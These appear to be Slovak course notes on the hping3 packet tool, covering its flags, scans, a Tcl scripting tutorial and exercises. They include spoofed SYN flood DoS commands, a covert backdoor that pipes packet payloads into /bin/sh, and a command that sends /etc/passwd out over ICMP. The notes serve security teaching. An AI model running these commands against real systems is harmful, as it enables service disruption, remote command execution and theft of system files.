## Čo je to hping ? 
Hping je command-line orientovaný TCP/IP packet asembler. Podporuje ICMP,TCP,UDP a RAW-IP protokoly.
Prioritne sa používa ako nástroj na testovanie sieťovej bezpečnosti, no okrem toho je možné ho využiť aj napríklad na testovanie rôznych webových služieb. 

V spojení s hping-om bol aj vynájdený tzv. Idle Scan portov - viď. nižšie.
[Par ukažok](https://thesprawl.org/research/hping/)

## Inštalácia

[Debian vdi](https://drive.google.com/open?id=0B5GbCCTY4-lwTUNFdHJSRnFaeDg)

`apt install hping3`

## Manual
[Man page](https://linux.die.net/man/8/hping3)
<br>
[API](http://wiki.hping.org/34) 
<br>
[TCL online book](http://www.invece.org/tclwise/introduction.html)

## Základy hping3

-p cieľový port<br>
-s zdrojový port<br>
-S SYN packet<br>
-c count - počet packet-ov<br>
-V verbose<br>
-w TCP veľkosť okna<br>
-d veľkosť dát<br>
-a adresa odosielateľa<br>
-z bind ctrl+z<br>
-t TTL<br>
-1 ICMP (icmp request)<br> 
    --icmptype <br>
    --icmpcode <br> 
-0 RAW IP <br>
-2 UDP <br>

Základný príkaz - pošle TCP packet k hostovi, bez flagov, každú sekundu


`hping3 host`



Klasický ping 


`hping3 -1 google.com`

Otvorený port


`hping3 -V -S -p 80 -s 5050 google.com`


`hping3 -V -S -p ++80 -s 5050 google.com -c 5 `

XMAS Scan

`hping3 -c 1 -V -p 80 -s 5050 -M 0 -UPF google.com`


-URG+PSH+FIN flags
-Port closed - TCP RST reply
-Port open - No reply


Získanie sekvenčných čísel: 


`hping3 ip_adresa -Q -p 139 -S`


DoS útok


1:


`hping3 -V -c 1000000 -d 120 -S -w 64 -p 445 -s 445 --flood --rand-source IP`


2:


`hping3 -S -P -U -V --rand-source --flood -p 445 IP (35.78 || 35.29)`


Bind ctrl+z



`hping3 -I enp0s3 -z -t 6 -S mail.test.com -p 143 `


Listen mod - počúva všetko so signatúrou HTTP - obsahuje to packet


`hping3 -9 HTTP -I enp0s3`
`hping3 --listen HTTP -I enp0s3`
___
## Idle Scan

![](https://upload.wikimedia.org/wikipedia/commons/e/ef/Idlescan.png)

Sken, či je id inkrementované
`hping3 -I enp0s3 -SA 192.168.10.1`


`hping3 -I enp0s3 -SA -r 192.168.10.1`

`hping3 -I enp0s3 -a 192.168.10.1 -S 192.168.10.33 -p ++20`

Otázka, prečo musíme špecifikovať -I ako interface ?

## TCL

Jednoduchý skriptovací jazyk. Ak sa spustí hping3 samostatne - zobrazí sa nám TCL shell kde môžeme skriptovať. Taktiež je možné skripty spustiť zo súboru:

`hping3 exec skript.htcl vstup1 vstup2 vstup3 ... `
     
    #!/usr/bin/tclsh
    #This is just comment!
    set $hello HELLO
    set $hello
    puts $hello
    puts "$hello WORLD!"
    puts [set $hello ahoj]

V TCL je všetko string! Dôležité premenné:

    argc
    argv

`set` nastaví alebo vypíše premennú (podľa počtu vstupov)
`put` vypíše premennú

`Expr` vypočíta matematický výraz

`set a "2"; set b "0+30"; expr $a$b`

### if

`if 1 {puts Hello!} {puts Ciao!}`

    
    if {$a > 4} {
        puts Hello!
    }

    if {$a > 0} {
       set x "It's positive"
    } elseif {$a < 0} {
       set x "It's negative"
    } else {
       set x "It's zero"
    }

### List

    % lindex "this is a list" 1
    is
    % llength "a b c"
    3
    % set mylist [list a b [list 1 2 3 4] c d]
    a b {1 2 3 4} c d
    % lindex $mylist 2 2
    3

    % set mylist "foo bar biz! Tcl"
    foo bar biz! Tcl
    % lindex $mylist end
    Tcl
    % lindex $mylist end-1
    biz!

### for each



    set mylist {1 2 3 4 5 6}
    foreach {x y} $mylist {
	    puts "$x+$y = [expr $x+$y]"
    }


### array


    set languages(0) Tcl
    set languages(1) "C Language"
    puts $languages(0)
    puts $languages(1)
    puts  [array size languages]


### procedures

    proc avg {numbers} {
        set sum 0
    foreach number $numbers {
        set sum  [expr $sum + $number]
        }
        set average [expr $sum/[llength $numbers]]
    return $average
    }
    puts [avg {70 80 50 60}]
    puts [avg {70 80 50 }]

### loop

    for { set a 10}  {$a < 20} {incr a} {
        puts "value of a: $a"
    }

### after

    after 10 send_probe
    after idle recv_probe

### dictionary

    [dict set dictname key value]
    [dict size dictname]
    [dict get $dictname $keyname]
    [dict exists $dictname $key]


### file

    set a [open myfile]
    set lines [split [read $a] "\n"]
    close $a;
    foreach line $lines {
        # do something with each line...
    }



Úloha: Naprogramujte faktorial - rekurzívne a nerekurzívne!

Úloha: Vypíšte všetko, čo dostanete na vstup!

Úloha: Vypíšte počet výskytov každého slova (1 riadok = 1 slovo) v súbore ktorý dostane skript na vstup!


## TCL a hping3
[API](http://wiki.hping.org/34)


    hping send "ip(saddr=,daddr=,ttl=255)+tcp(sport=666,dport=80,flags=s)"

    while 1 {
        set p [lindex [hping recv enp0s3] 0]
        puts "[hping getfield data str $p]"
    }



ip(ihl=0x5,ver=0x4,tos=0x00,totlen=52,id=28880,fragoff=0,mf=0,df=1,rf=0,ttl=64,proto=6,cksum=0x5bbe,saddr=192.168.1.100,\
   daddr=72.14.207.99)+tcp(sport=666,dport=80,seq=1804471615,ack=3634589598,x2=0x0,off=8,flags=a,win=62694,cksum=0xda46,urp=0)\
   +tcp.nop()+tcp.nop()+tcp.timestamp(val=54111314,ecr=1049055856)+data(....)

Úloha: Naprogramujte skenovanie portov (v rozsahu, ktorý dostanete na vstupe) na adresu zadanu vstupom!

Úloha: Napíšte skript, ktorý bude simulovať TTL!

[hpingstdlib.htcl](http://wiki.hping.org/145)

### Hping ako malware

`hping3 -I enp0s3 -9 secret | /bin/sh`

`hping3 -R localhost -e secret -E commands_file -d 100 -c 1`

### Hping na prenos súborov

`hping3 -1 localhost -9 signature -I enp0s3`

`hping3 -1 localhost -e signature -E /etc/passwd -d 2000`


